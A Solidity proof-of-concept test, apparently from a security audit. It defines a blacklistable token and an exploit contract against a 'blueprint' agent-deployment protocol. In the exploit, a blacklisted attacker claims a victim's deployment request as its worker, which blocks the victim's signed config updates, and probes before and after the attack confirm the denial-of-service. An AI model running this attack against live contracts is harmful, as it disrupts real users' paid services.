// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract BlacklistToken_9120_L01_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => bool) public blacklisted;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function setBlacklisted(address who, bool value) external {
        blacklisted[who] = value;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(!blacklisted[from] && !blacklisted[to], "blacklisted");
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(!blacklisted[from] && !blacklisted[to], "blacklisted");
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
    }
}

contract Exploit_9120_L01_r1 is ExhibitHarness {
    BlacklistToken_9120_L01_r1 internal token;
    address internal victim;
    address internal attacker = address(0xBAD);
    address internal normalWorker = address(0x1234);
    address internal relayer = address(0xCAFE);

    uint256 internal constant VICTIM_PK = 0xB0B;
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER_URL = "server";
    string internal constant CONFIG = "config";
    string internal constant SIG_SERVER = "app.crestal.network";

    bytes32 internal project1;
    bytes32 internal project2;
    bytes32 internal req1;
    bytes32 internal req2;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        token = new BlacklistToken_9120_L01_r1();
        _measureToken(address(token));

        _setupPaymentAndRequests();
        _beforeProbe();
        _attack();
        _afterProbe();
    }

    function _setupPaymentAndRequests() internal {
        blueprint.addPaymentAddress(address(token));
        blueprint.setUpdateCreateAgentTokenCost(address(token), 100e18);

        token.mint(victim, 1000e18);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);

        project1 = keccak256("project1");
        project2 = keccak256("project2");

        vm.startPrank(victim);
        req1 = blueprint.createAgentWithToken(project1, PROPOSAL, address(0), SERVER_URL, address(token));
        req2 = blueprint.createAgentWithToken(project2, PROPOSAL, address(0), SERVER_URL, address(token));
        vm.stopPrank();
    }

    function _beforeProbe() internal {
        vm.prank(normalWorker);
        blueprint.submitDeploymentRequest(project1, req1);

        bytes memory sig = _signUpdate(project1);
        vm.prank(relayer);
        bool ok = _probe(
            "updateConfigWithSig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(token),
                project1,
                req1,
                CONFIG,
                sig
            )
        );
        assertTrue(ok, "before probe failed");
    }

    function _attack() internal {
        token.setBlacklisted(attacker, true);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(project2, req2);
    }

    function _afterProbe() internal {
        bytes memory sig = _signUpdate(project2);
        vm.prank(relayer);
        bool ok = _probe(
            "updateConfigWithSig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(token),
                project2,
                req2,
                CONFIG,
                sig
            )
        );
        assertFalse(ok, "update should be blocked by blacklisted worker");
    }

    function _signUpdate(bytes32 projectId) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SIG_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
